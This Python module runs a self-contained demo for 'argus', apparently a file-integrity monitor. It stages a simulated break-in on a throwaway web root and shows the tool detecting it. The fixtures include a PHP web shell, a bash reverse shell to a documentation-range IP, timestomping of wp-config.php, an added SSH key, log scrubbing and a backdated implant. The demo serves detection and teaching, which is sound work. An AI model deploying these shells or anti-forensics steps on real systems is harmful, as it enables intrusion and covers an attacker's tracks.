"""``argus demo``: the whole story in about ten seconds, in a throwaway directory.

1. A healthy little web root is sealed.
2. Hermes breaks in: a web shell, a timestomped backdoor, an SSH key, a reverse shell, a
   scrubbed log, a backdated implant. A couple of harmless edits happen too.
3. ``argus scan`` triages it: the attacks rise to the top, the harmless edits sink.
4. Hermes rewrites the baseline to absorb his changes. argus refuses it (exit 2).
5. The journal still holds the scan that caught him.

Everything happens in a temp directory with a temp key. Nothing outside it is touched, and the
"malicious" files are inert text that only *look* like attacker tooling, with documentation-range
IPs (198.51.100.0/24, 203.0.113.0/24).
"""

from __future__ import annotations

import contextlib
import json
import os
import shutil
import tempfile
import time
from collections.abc import Callable
from pathlib import Path

OLD = 1_552_521_600  # 2019-03-14: what the backdated implant claims


def _write(root: Path, rel: str, text: str) -> Path:
    p = root / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8", newline="\n")  # same bytes, and the same story, on every OS
    return p


def healthy_site(root: Path) -> None:
    _write(root, "index.php", "<?php require 'wp-config.php'; echo render_home();\n")
    _write(root, "wp-config.php", "<?php define('DB_HOST', 'localhost');\n")
    _write(root, "about.html", "<h1>About us</h1>\n")
    _write(root, "uploads/invoice-2026.pdf", "%PDF-1.7 (pretend this is a PDF)\n")
    _write(root, "logs/access.log", "203.0.113.9 - - GET / 200\n198.51.100.7 - - POST /wp-login.php 200\n")
    _write(root, "logs/error.log", "[notice] server started\n")
    _write(root, ".ssh/authorized_keys", "ssh-ed25519 AAAAC3Nza... admin@laptop\n")


def _timestomp(root: Path) -> None:
    cfg = root / "wp-config.php"
    st = cfg.stat()
    cfg.write_text("<?php define('DB_HOST', 'localhost'); @include '/tmp/.x';\n", encoding="utf-8", newline="\n")
    os.utime(cfg, ns=(st.st_atime_ns, st.st_mtime_ns))


def _append(root: Path, rel: str, text: str) -> None:
    with open(root / rel, "a", encoding="utf-8", newline="\n") as fh:
        fh.write(text)


def _backdate(root: Path) -> None:
    implant = _write(root, "lib/libcache.so", "\x7fELF (inert stand-in for a dropped binary)\n")
    os.utime(implant, (OLD, OLD))


# (what the narrator says, what happens)
ATTACKS: tuple[tuple[str, Callable[[Path], None]], ...] = (
    ("drops a web shell disguised as an image   uploads/avatar.jpg.php",
     lambda r: _write(r, "uploads/avatar.jpg.php", "<?php system($_GET['c']); ?>\n")),
    ("backdoors wp-config.php, then puts the old mtime back",
     _timestomp),
    ("adds his own SSH key                       .ssh/authorized_keys",
     lambda r: _append(r, ".ssh/authorized_keys", "ssh-ed25519 AAAAC3Nza... root@kali\n")),
    ("leaves a reverse shell for later           .cache/.update.sh",
     lambda r: _write(r, ".cache/.update.sh", "#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n")),
    ("scrubs his own line out of the access log  logs/access.log",
     lambda r: _write(r, "logs/access.log", "203.0.113.9 - - GET / 200\n")),
    ("plants an implant and backdates it to 2019 lib/libcache.so",
     _backdate),
)  # fmt: skip

CHURN: tuple[tuple[str, Callable[[Path], None]], ...] = (
    ("someone edits the About page", lambda r: _write(r, "about.html", "<h1>About us</h1><p>Now hiring!</p>\n")),
    ("the web server appends to its error log", lambda r: _append(r, "logs/error.log", "[notice] graceful restart\n")),
)


class _Narrator:
    def __init__(self, pace: float, color: bool) -> None:
        self.pace, self.color = pace, color

    def _c(self, code: str, text: str) -> str:
        return f"\033[{code}m{text}\033[0m" if self.color else text

    def step(self, n: int, title: str) -> None:
        time.sleep(self.pace)
        print(f"\n{self._c('1;36', f'[{n}/5]')} {self._c('1', title)}", flush=True)

    def say(self, text: str, code: str = "2") -> None:
        time.sleep(self.pace / 4)
        print(f"      {self._c(code, text)}", flush=True)

    def cmd(self, text: str) -> None:
        time.sleep(self.pace / 2)
        print(f"\n{self._c('1;33', '$')} {text}", flush=True)


@contextlib.contextmanager
def _sandbox():
    work = Path(tempfile.mkdtemp(prefix="argus-demo-"))
    saved = {k: os.environ.get(k) for k in ("ARGUS_HOME", "ARGUS_KEY")}
    os.environ["ARGUS_HOME"] = str(work / "keyring")
    os.environ.pop("ARGUS_KEY", None)
    try:
        yield work
    finally:
        for k, v in saved.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        shutil.rmtree(work, ignore_errors=True)


def run(report: Path | None = None, pace: float = 0.0, color: bool = False, open_report: bool = False) -> int:
    """Play the demo. Returns 0 when every act turned out the way the story says it should."""
    from . import cli  # late import: cli imports this module

    n = _Narrator(pace, color)
    ok = True
    with _sandbox() as work:
        root = work / "www"
        healthy_site(root)

        n.step(1, "A healthy little web root. argus seals it.")
        n.cmd("argus init www")
        cli.main(["init", str(root)])

        n.step(2, "Hermes breaks in.")
        for line, act in ATTACKS:
            act(root)
            n.say(f"Hermes {line}", "31")
        for line, act in CHURN:
            act(root)
            n.say(f"meanwhile, {line} (harmless)")

        n.step(3, "argus triages what changed. The attacks rise; the harmless edits sink.")
        n.cmd("argus scan www" + (f" --report {report.name}" if report else ""))
        code = cli.main(["scan", str(root)] + (["--report", str(report)] if report else []))
        ok &= code == cli.EXIT_DRIFT

        n.step(4, "Hermes rewrites the baseline so his files look like they were always there.")
        bpath = root / ".argus" / "baseline.json"
        doc = json.loads(bpath.read_text(encoding="utf-8"))
        doc["files"]["uploads/avatar.jpg.php"] = doc["files"]["index.php"]
        bpath.write_text(json.dumps(doc), encoding="utf-8")
        n.say("he can edit the file, but he doesn't have the key that sealed it", "31")
        n.cmd("argus scan www")
        code = cli.main(["scan", str(root)])
        ok &= code == cli.EXIT_HERMES

        n.step(5, "He can't erase history either. The journal still holds the scan that caught him.")
        n.cmd("argus log www")
        cli.main(["log", str(root)])

        print()
        if report:
            n.say(f"report: {report}", "1")
            if open_report:
                import webbrowser

                webbrowser.open(report.resolve().as_uri())
        n.say("next: argus init /srv/www, then argus scan or argus watch. Docs: README.md", "1")
    return 0 if ok else 1
